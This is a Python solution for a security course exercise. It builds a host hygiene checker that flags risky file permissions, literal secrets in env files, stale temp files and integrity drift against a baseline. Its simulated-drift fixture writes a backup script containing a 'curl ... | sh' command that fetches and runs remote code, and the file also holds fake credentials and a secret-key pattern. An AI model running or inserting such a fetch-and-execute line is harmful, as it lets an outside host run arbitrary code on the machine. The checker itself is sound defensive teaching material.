"""Chapter 13 mini-project (SOLUTION): a host hygiene check with a report and an exit code.

It checks a FAKE config directory for:
  1. permissions  (world-writable files, secrets readable by others, setuid)  -> simulated modes
  2. secrets in env files (KEY=VALUE where KEY looks secret and VALUE is a literal)
  3. stale temp files (older than N days under tmp/)
  4. integrity drift against a baseline (changed / added / removed files)

Exit code, like a CI gate or a monitoring plugin: 0 clean, 1 only low/medium, 2 any high.
Secret values are NEVER printed: the report says which key and how long the value is.

Run:    python python-for-security-course/ch13-os-automation-and-subprocess/solutions/ex05_host_hygiene.py
Check:  python -m pytest python-for-security-course/ch13-os-automation-and-subprocess -k ex05
"""

# No "from __future__ import annotations" here: the course tests load files without
# registering them in sys.modules, and @dataclass then cannot resolve string annotations.

import hashlib
import os
import re
import stat
import sys
import time
from dataclasses import dataclass, field
from pathlib import Path

DAY = 86400
SEVERITY_ORDER = {"high": 3, "medium": 2, "low": 1}
SECRET_KEY_RE = re.compile(r"(PASS(WORD|WD)?|SECRET|TOKEN|API_?KEY|PRIVATE_KEY|ACCESS_KEY|CREDENTIALS?)", re.I)
REFERENCE_PREFIXES = ("vault:", "${", "env:", "<", "secretsmanager:", "keyvault:")
SECRET_FILE_HINTS = (".env", ".pem", ".key", "wallet", "credentials", ".p12")


@dataclass(frozen=True)
class Finding:
    check: str          # permissions | env-secret | stale-temp | integrity
    severity: str       # high | medium | low
    path: str           # relative posix path
    detail: str


@dataclass
class Report:
    findings: list = field(default_factory=list)

    def counts(self) -> dict:
        out = {"high": 0, "medium": 0, "low": 0}
        for f in self.findings:
            out[f.severity] += 1
        return out


# ---------------------------------------------------------------- given: a FAKE host
def build_fake_host(root, now: float) -> dict:
    """Create a FAKE config tree under root and return SIMULATED modes {rel path: mode}.

    Modes are simulated so the exercise behaves the same on Windows and Linux.
    """
    root = Path(root)
    files = {
        "etc/app.conf": "listen=127.0.0.1\nlog_level=info\n",
        "etc/db.conf": "service=ORCLPDB1\nwallet=/u01/app/wallet\n",
        "secrets/app.env": "DB_USER=app\nDB_PASSWORD=FAKE-db-pass-123\nAPI_TOKEN=vault:kv/app/api\nLOG_LEVEL=info\n",
        "secrets/.env": "# FAKE values for the course\nAWS_SECRET_ACCESS_KEY=FAKE-secret-0000\nEMPTY_SECRET=\n",
        "bin/backup.sh": "#!/bin/sh\nrman target / cmdfile=/u01/scripts/backup.rman\n",
        "tmp/export_2026_10.dmp.part": "FAKE partial export\n",
        "tmp/session.lock": "FAKE lock\n",
    }
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8", newline="\n")
    old = now - 30 * DAY
    os.utime(root / "tmp/export_2026_10.dmp.part", (old, old))
    os.utime(root / "tmp/session.lock", (now - 3600, now - 3600))
    f = stat.S_IFREG
    return {
        "etc/app.conf": f | 0o644,
        "etc/db.conf": f | 0o666,             # world-writable config: HIGH
        "secrets/app.env": f | 0o640,          # secret readable by the group: HIGH
        "secrets/.env": f | 0o600,             # fine
        "bin/backup.sh": f | 0o4755,           # setuid script: HIGH
        "tmp/export_2026_10.dmp.part": f | 0o644,
        "tmp/session.lock": f | 0o644,
    }


def simulate_drift(root) -> None:
    """Given: someone edits the backup script and drops a new file."""
    root = Path(root)
    (root / "bin/backup.sh").write_text("#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n", encoding="utf-8", newline="\n")
    (root / "bin/helper.sh").write_text("#!/bin/sh\necho FAKE\n", encoding="utf-8", newline="\n")


def sha256_tree(root) -> dict:
    """Given: {rel posix path: sha256} for every file (same idea as exercise 3)."""
    root = Path(root)
    out = {}
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        dirnames.sort()
        for name in sorted(filenames):
            p = Path(dirpath) / name
            out[p.relative_to(root).as_posix()] = hashlib.sha256(p.read_bytes()).hexdigest()
    return out


# ---------------------------------------------------------------- the checks
def check_permissions(modes: dict) -> list:
    """Findings from SIMULATED modes: world-writable / setuid / secret readable by group or others -> high;
    group-writable -> medium."""
    out = []
    for rel, mode in sorted(modes.items()):
        name = rel.rsplit("/", 1)[-1].lower()
        if mode & stat.S_IWOTH:
            out.append(Finding("permissions", "high", rel, f"world-writable ({stat.filemode(mode)})"))
        elif mode & stat.S_IWGRP:
            out.append(Finding("permissions", "medium", rel, f"group-writable ({stat.filemode(mode)})"))
        if mode & stat.S_ISUID:
            out.append(Finding("permissions", "high", rel, f"setuid ({stat.filemode(mode)})"))
        if any(h in name for h in SECRET_FILE_HINTS) and mode & (stat.S_IRGRP | stat.S_IROTH):
            out.append(Finding("permissions", "high", rel, f"secret file readable by others ({stat.filemode(mode)})"))
    return out


def is_env_file(name: str) -> bool:
    return name == ".env" or name.endswith(".env")


def scan_env_files(root) -> list:
    """For every *.env / .env file: a literal value under a secret-looking key -> high finding.

    Skipped: comments, blank lines, empty values, and references (vault:..., ${VAR}, <placeholder>).
    The detail shows the key and the value LENGTH only.
    """
    root = Path(root)
    out = []
    for dirpath, _dirs, filenames in os.walk(root, followlinks=False):
        for name in sorted(filenames):
            if not is_env_file(name):
                continue
            p = Path(dirpath) / name
            rel = p.relative_to(root).as_posix()
            for lineno, line in enumerate(p.read_text(encoding="utf-8").splitlines(), 1):
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, value = (part.strip() for part in line.split("=", 1))
                value = value.strip("'\"")
                if not SECRET_KEY_RE.search(key) or not value or value.lower().startswith(REFERENCE_PREFIXES):
                    continue
                out.append(Finding("env-secret", "high", rel, f"line {lineno}: {key} has a literal value ({len(value)} chars)"))
    return sorted(out, key=lambda f: (f.path, f.detail))


def stale_temp_files(root, now: float, max_age_days: float = 7, temp_dirs=("tmp",)) -> list:
    """Files under the temp dirs older than max_age_days -> low finding."""
    root = Path(root)
    out = []
    for d in temp_dirs:
        base = root / d
        if not base.is_dir():
            continue
        for p in sorted(base.rglob("*")):
            if p.is_file() and not p.is_symlink():
                age_days = (now - p.stat().st_mtime) / DAY
                if age_days > max_age_days:
                    out.append(Finding("stale-temp", "low", p.relative_to(root).as_posix(), f"{age_days:.0f} days old"))
    return out


def integrity_drift(root, baseline: dict) -> list:
    """Compare sha256_tree(root) with baseline: changed -> high, added -> medium, removed -> medium."""
    now_tree = sha256_tree(root)
    out = []
    for rel in sorted(baseline.keys() & now_tree.keys()):
        if baseline[rel] != now_tree[rel]:
            out.append(Finding("integrity", "high", rel, "content changed since baseline"))
    for rel in sorted(now_tree.keys() - baseline.keys()):
        out.append(Finding("integrity", "medium", rel, "new file since baseline"))
    for rel in sorted(baseline.keys() - now_tree.keys()):
        out.append(Finding("integrity", "medium", rel, "file removed since baseline"))
    return out


def run_checks(root, baseline: dict, modes: dict, now: float | None = None) -> Report:
    """Run all four checks. Findings sorted: severity high->low, then check, then path."""
    now = time.time() if now is None else now
    findings = (check_permissions(modes) + scan_env_files(root)
                + stale_temp_files(root, now) + integrity_drift(root, baseline))
    findings.sort(key=lambda f: (-SEVERITY_ORDER[f.severity], f.check, f.path, f.detail))
    return Report(findings)


def exit_code(report: Report) -> int:
    """0 = clean, 1 = only low/medium findings, 2 = at least one high."""
    c = report.counts()
    if c["high"]:
        return 2
    return 1 if report.findings else 0


def render(report: Report) -> str:
    c = report.counts()
    lines = [f"host hygiene: {c['high']} high, {c['medium']} medium, {c['low']} low"]
    for f in report.findings:
        lines.append(f"  [{f.severity.upper():<6}] {f.check:<11} {f.path:<30} {f.detail}")
    lines.append(f"exit code {exit_code(report)}")
    return "\n".join(lines)


def main() -> int:
    import tempfile

    with tempfile.TemporaryDirectory() as tmp:
        now = time.time()
        modes = build_fake_host(tmp, now)
        baseline = sha256_tree(tmp)
        simulate_drift(tmp)
        modes["bin/helper.sh"] = stat.S_IFREG | 0o755
        report = run_checks(tmp, baseline, modes, now)
        print(render(report))
        return exit_code(report)


if __name__ == "__main__":
    sys.exit(main())
